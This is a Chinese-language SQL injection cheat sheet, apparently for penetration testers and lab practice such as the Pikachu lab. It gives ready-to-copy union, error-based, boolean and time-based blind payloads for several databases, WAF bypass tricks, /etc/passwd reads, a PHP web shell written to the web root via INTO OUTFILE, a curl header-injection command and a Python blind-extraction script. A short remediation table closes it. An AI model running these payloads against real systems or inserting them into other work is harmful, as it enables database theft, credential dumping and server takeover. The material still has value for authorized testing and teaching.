# SQL 注入常用语句速查

> 一句话用法：先看第 1 节定位，再看第 2 节选类型，然后直接抄对应小节的模板。
> payload 里的引号按目标实际写法替换（单引号 / 双引号 / 无引号），注释用 `-- -` 或 `#`。

---

## 1. 定位：先确认三件事

### 1.1 有没有注入

| 发送 | 看到 | 结论 |
|---|---|---|
| `'` | SQL 语法报错 | 有注入，报错外泄 |
| `'` | 500 / 空白 / 长度突变 | 可能有，错误被吞 |
| `'` | 与基线一字不差 | 被转义，换参数或换点 |
| `''` | 报错消失 | 确认单引号闭合 |

### 1.2 什么语句类型

| 观察 | 推断 | 打法 |
|---|---|---|
| 页面有查询结果回显 | SELECT | 联合注入 |
| 无结果回显，但有 SQL 报错 | 任意 | 报错注入 |
| 无回显，真假响应不同 | 任意 | 布尔盲注 |
| 无回显、无差异 | INSERT/UPDATE | 时间盲注 |
| `order by 1` 就报错 | 非 SELECT | 放弃联合 |

### 1.3 闭合与注释

| 场景 | 闭合 | 注释 |
|---|---|---|
| 字符型单引号 | `'` | `-- -` 或 `#` |
| 字符型双引号 | `"` | 同上 |
| 数字型 | 不加引号 | 同上 |
| 括号包裹 | `')` | 同上 |
| LIKE 搜索 | `%'` | 同上 |

---

## 2. 四种注入骨架（背这四行）

```sql
-- 联合：结果印在页面上
-1 union select 1,2,3-- -

-- 报错：结果塞进报错
' and updatexml(1,concat(0x7e,(select database())),1)-- -

-- 布尔：结果变成"页面变不变"
' and ascii(substr((select database()),1,1))>100-- -

-- 时间：结果变成"快慢"
' and if(ascii(substr((select database()),1,1))>100,sleep(2),0)-- -
```

---

## 3. 取值积木（四种注入共用）

### 3.1 取一个字符

```sql
substr('pikachu',1,1)                    -- p，位置从 1 开始
mid('pikachu',1,1)                       -- 同上，少两个字符
ascii('p')                               -- 112
ascii(substr((select database()),1,1))   -- 当前库第一个字符的 ASCII
length((select database()))              -- 库名长度
```

**必记：`ascii(substr((select X),POS,1))` 是万能取值器。**

### 3.2 拼多行/多列

```sql
concat(username,0x3a,password)                                  -- 单行内拼接，0x3a 是 :
group_concat(username,0x3a,password)                            -- 多行拼一串
concat_ws(0x3a,username,password)                               -- 带分隔符
```

`group_concat` 默认上限 1024 字节，超出截断：

```sql
select @@group_concat_max_len;
set session group_concat_max_len=99999;   -- 需要能执行多条
```

### 3.3 条件构造

```sql
if(条件, 真值, 假值)
case when 条件 then 1 else 0 end

length((select X))=7
ascii(substr((select X),1,1))>100
(select count(*) from users)>0
substr((select X),1,5)='admin'
```

---

## 4. 联合注入完整流水线

### 4.1 数显列数

```sql
' order by 1-- -
' order by 2-- -
' order by 3-- -        -- 报 Unknown column '3' in 'order clause' → 列数是 2
```

### 4.2 找回显位

```sql
-1 union select 1,2,3-- -          -- 前面加 -1 让原查询空
```

页面出现哪个数字，那个位置就是回显位。

### 4.3 取元信息

```sql
-1 union select 1,database(),3-- -
-1 union select 1,version(),3-- -
-1 union select 1,user(),3-- -
-1 union select 1,@@version_comment,3-- -
```

### 4.4 取表名

```sql
-1 union select 1,group_concat(table_name),3
  from information_schema.tables where table_schema=database()-- -
```

### 4.5 取列名

```sql
-1 union select 1,group_concat(column_name),3
  from information_schema.columns where table_name='users'-- -
```

### 4.6 取数据

```sql
-1 union select 1,group_concat(username,0x3a,password),3 from users-- -
-1 union select 1,concat(username,0x3a,password),3 from users limit 0,1-- -
```

### 4.7 只有一列时

```sql
-1 union select group_concat(table_name,0x3a,column_name)
  from information_schema.columns where table_schema=database()-- -
```

---

## 5. 报错注入

### 5.1 MySQL

```sql
-- updatexml：3 个参数
' and updatexml(1,concat(0x7e,(select database())),1)-- -

-- extractvalue：2 个参数
' and extractvalue(1,concat(0x7e,(select database())))-- -

-- 前两个被禁：floor + rand 报错
' and (select 1 from (select count(*),concat((select database()),floor(rand(0)*2))x
  from information_schema.tables group by x)a)-- -

-- 版本差异报错
' and (select 1 from (select count(*),concat(version(),floor(rand(0)*2))x
  from information_schema.tables group by x)a)-- -
```

报错回显：`XPATH syntax error: '~pikachu'`

**32 字符上限**，超了分段：

```sql
' and updatexml(1,concat(0x7e,substr((select group_concat(table_name)
  from information_schema.tables where table_schema=database()),1,30)),1)-- -
```

### 5.2 其他数据库

| 库 | 报错 payload |
|---|---|
| MSSQL | `' and 1=convert(int,(select @@version))-- -` |
| PostgreSQL | `' and 1=cast((select version()) as int)-- -` |
| Oracle | `' and 1=ctxsys.drithsx.sn(1,(select banner from v$version where rownum=1))-- -` |
| SQLite | 无报错注入，只能盲注 |

---

## 6. 布尔盲注

### 6.1 模板

```sql
' and (条件)-- -
' and (条件) and '1'='1
```

判据：真 → 页面正常；假 → 页面变（少内容/报错/空白）。

### 6.2 条件库

```sql
-- 库名长度
length(database())=7

-- 表数量
(select count(*) from information_schema.tables where table_schema=database())=8

-- 第 n 张表名长度
length((select table_name from information_schema.tables
  where table_schema=database() limit 0,1))=5

-- 字符二分
ascii(substr((select table_name from information_schema.tables
  where table_schema=database() limit 0,1),1,1))>100

-- 行数
(select count(*) from users)>0

-- 直接比字符串
substr((select password from users limit 0,1),1,5)='e10ad'
```

### 6.3 提速

| 技巧 | 说明 |
|---|---|
| 先量长度 | `length()` 定终点，少一半请求 |
| 二分 | 7 次/字符，别线性 1..127 |
| 位运算 | `ascii(...)&1`、`&2`、`&4` 并行探 7 位 |
| 先取表名再取列名 | 别猜 |
| 失败重试 | 网络抖动会误判 |

---

## 7. 时间盲注

### 7.1 模板

```sql
' and sleep(2)-- -                                  -- 先确认能睡
' and if(条件,sleep(2),0)-- -                       -- 主模板
' and case when 条件 then sleep(2) else 0 end-- -
```

### 7.2 各库延时函数

| 库 | 延时 |
|---|---|
| MySQL | `sleep(2)` |
| MySQL 备用 | `benchmark(10000000,md5(1))` |
| PostgreSQL | `pg_sleep(2)` |
| MSSQL | `waitfor delay '0:0:2'` |
| Oracle | `dbms_pipe.receive_message(('a'),2)` |
| SQLite | `randomblob(100000000)` |

### 7.3 完整取数

```sql
-- 库名长度
' and if(length(database())=7,sleep(2),0)-- -

-- 第一个字符是否 >100
' and if(ascii(substr(database(),1,1))>100,sleep(2),0)-- -

-- 表名
' and if(ascii(substr((select table_name from information_schema.tables
  where table_schema=database() limit 0,1),1,1))>100,sleep(2),0)-- -

-- 密码
' and if(ascii(substr((select password from users limit 0,1),1,1))>100,sleep(2),0)-- -
```

判据：响应 ≥2 秒 = 真，立即返回 = 假。

---

## 8. 元数据与系统信息

### 8.1 必查四项

```sql
database()            -- 当前库
version()             -- 版本
user()                -- 当前用户（判断权限）
@@version_comment     -- MySQL / MariaDB
```

### 8.2 信息表

| 表 | 关键列 |
|---|---|
| information_schema.schemata | schema_name |
| information_schema.tables | table_schema, table_name |
| information_schema.columns | table_name, column_name, data_type |

```sql
-- 所有库
select group_concat(schema_name) from information_schema.schemata;

-- 指定库所有表
select group_concat(table_name) from information_schema.tables
where table_schema='pikachu';

-- 指定表所有列
select group_concat(column_name) from information_schema.columns
where table_name='users';
```

### 8.3 高权限才有的

```sql
@@datadir              -- 数据目录
@@basedir              -- 安装目录
@@secure_file_priv     -- 文件读写限制（空=不限，目录=只能该目录，NULL=禁止）
@@hostname
@@global.port
```

---

## 9. 读写文件与提权

### 9.1 读文件

```sql
' union select 1,load_file('/etc/passwd'),3-- -
' union select 1,load_file('C:\\Windows\\win.ini'),3-- -
```

前提：有 FILE 权限、`secure_file_priv` 允许、文件可读、路径绝对。

### 9.2 写文件（getshell 常用）

```sql
' union select 1,'<?php eval($_POST[1]);?>',3
  into outfile '/var/www/html/shell.php'-- -
```

四个前提：

1. FILE 权限
2. `secure_file_priv` 为空或包含目标目录
3. 目录可写
4. 目标路径绝对且已知（可用 `@@datadir` 推）

### 9.3 判断能不能写

```sql
select @@secure_file_priv;   -- NULL → 完全禁止
show variables like '%secure%';
```

---

## 10. 各数据库差异速查

| 项 | MySQL | MSSQL | PostgreSQL | Oracle | SQLite |
|---|---|---|---|---|---|
| 查库 | database() | db_name() | current_database() | select ora_database_name from dual | 无（单文件） |
| 版本 | version() | @@version | version() | select banner from v$version | sqlite_version() |
| 当前用户 | user() | system_user | current_user | select user from dual | 无 |
| 元数据表 | information_schema | sys.objects | pg_catalog | all_tables | sqlite_master |
| 拼接 | concat(a,b) | a+b | a\|\|b | a\|\|b | a\|\|b |
| 注释 | -- - / # | -- | -- | -- | -- |
| 分号多语句 | 需特定驱动 | 支持 | 支持 | 不支持 | 支持 |
| 报错注入 | updatexml | convert(int,) | cast(...as int) | ctxsys | 无 |
| 延时 | sleep() | waitfor delay | pg_sleep() | dbms_pipe | randomblob |
| 列表名 | information_schema.tables | sys.tables | pg_tables | all_tables | sqlite_master |

---

## 11. 绕过片段（WAF 在时按需拼）

### 11.1 空格

```sql
/**/       union/**/select
%09 %0a %0b %0c %0d %a0     -- tab、换行、垂直tab、换页、回车、不间断空格
()          union(select(1),2)
+           仅 URL 查询串里
```

### 11.2 关键字

| 被拦 | 替换 |
|---|---|
| union select | UNION/**/SELECT、ununionion selselectect |
| and / or | && / \|\|、%26%26 |
| 注释符 | /*!50000union*/ |
| = | like、regexp、between |
| 引号 | 0x68656c6c6f（十六进制）、char(104,101) |
| 逗号 | join、limit 1 offset 1 |
| 函数名 | 大小写混写、注释插入 UpDaTeXmL |

### 11.3 编码

| 层 | 例 |
|---|---|
| URL 编码 | %27 = ' |
| 双重编码 | %2527 → 解码一次得 %27 |
| Unicode | %u0027 |
| 宽字节 | %df%27（GBK 环境） |

### 11.4 数字型技巧

```sql
1&&1=1
1%2b1=2
1 like 1
1 regexp 1
```

---

## 12. 常用 payload 字典（直接抄）

### 12.1 探测

```sql
'
''
\
'
' and '1'='1
' and '1'='2
' or '1'='1
') or ('1'='1
%df%27
```

### 12.2 联合

```sql
-1 union select 1,2,3-- -
-1 union select 1,2,3,4,5-- -
-1 union select 1,database(),3-- -
-1 union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database()-- -
-1 union select 1,group_concat(column_name),3 from information_schema.columns where table_name='users'-- -
-1 union select 1,group_concat(username,0x3a,password),3 from users-- -
```

### 12.3 报错

```sql
' and updatexml(1,concat(0x7e,(select database())),1)-- -
' and extractvalue(1,concat(0x7e,(select database())))-- -
' and updatexml(1,concat(0x7e,substr((select group_concat(table_name) from information_schema.tables where table_schema=database()),1,30)),1)-- -
```

### 12.4 布尔

```sql
' and length(database())=7-- -
' and ascii(substr(database(),1,1))>100-- -
' and (select count(*) from users)>0-- -
' and (select count(*) from information_schema.tables where table_schema=database())=8-- -
```

### 12.5 时间

```sql
' and sleep(3)-- -
' and if(1=1,sleep(3),0)-- -
' or if(ascii(substr(database(),1,1))>100,sleep(3),0)-- -
';select pg_sleep(3)-- -
```

### 12.6 绕过

```sql
'/**/or/**/1=1-- -
'%09or%091=1-- -
' oR 1=1-- -
' or 0x31=0x31-- -
' union(select(1),2,3)-- -
```

---

## 13. 实战命令片段

### 13.1 curl 发 header 注入

```bash
curl -s 'http://target/sqli_header.php' \
  -H 'User-Agent: '"'"' or updatexml(1,concat(0x7e,database()),1) or '"'"' \
  -b 'PHPSESSID=xxx'
```

### 13.2 python 自动化取串

```python
import time
import requests

def dump(expr, sess, url, delay=2.0):
    """盲注逐字符取串：expr 是子查询，如 database()"""
    out = ""
    for pos in range(1, 200):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            payload = "' or if(ascii(substr(({}),{},1))>{},sleep({}),0) or '".format(expr, pos, mid, delay)
            t0 = time.time()
            sess.get(url, headers={"User-Agent": payload})
            if time.time() - t0 >= delay * 0.8:
                lo = mid + 1          # 条件为真
            else:
                hi = mid              # 条件为假
        if lo <= 32 or lo >= 127:
            break
        out += chr(lo)
        print(pos, out)
    return out
```

### 13.3 常用判断

| 目的 | 命令 |
|---|---|
| 确认能睡 | `' and sleep(3)-- -` |
| 列数 | `order by N` 递增 |
| 回显位 | `union select 1,2,3` |
| 权限 | `select user(),@@secure_file_priv` |

---

## 14. 修复（写报告用）

| 措施 | 说明 |
|---|---|
| 预处理语句 | PDO / mysqli prepare，参数不拼字符串 |
| 白名单 | 表名、列名、排序字段用映射表，不接收用户输入 |
| 类型转换 | 数字参数 `(int)$id` |
| 转义 | `mysqli_real_escape_string`（兜底，不是首选） |
| 最小权限 | Web 账号只给 SELECT/INSERT，不给 FILE |
| 关报错 | `display_errors=Off`，错误写日志 |
| WAF | 只挡已知 payload，不能替代修复 |

---

## 15. 一页速记

```text
定位：' → 报错? → order by 数 → union 试回显 → 没有就报错/盲注
四种：union / updatexml / ascii(substr)> / if(...,sleep)
取字符：ascii(substr((select X),POS,1))
量长度：length((select X))
拼多行：group_concat(X)
不知道表：information_schema.tables / .columns
报错上限：32 字符，用 substr 分段
盲注提速：先长度、再二分、位运算并行
写文件前提：FILE 权限 + secure_file_priv + 目录可写
修复：预处理 > 白名单 > 转义
```
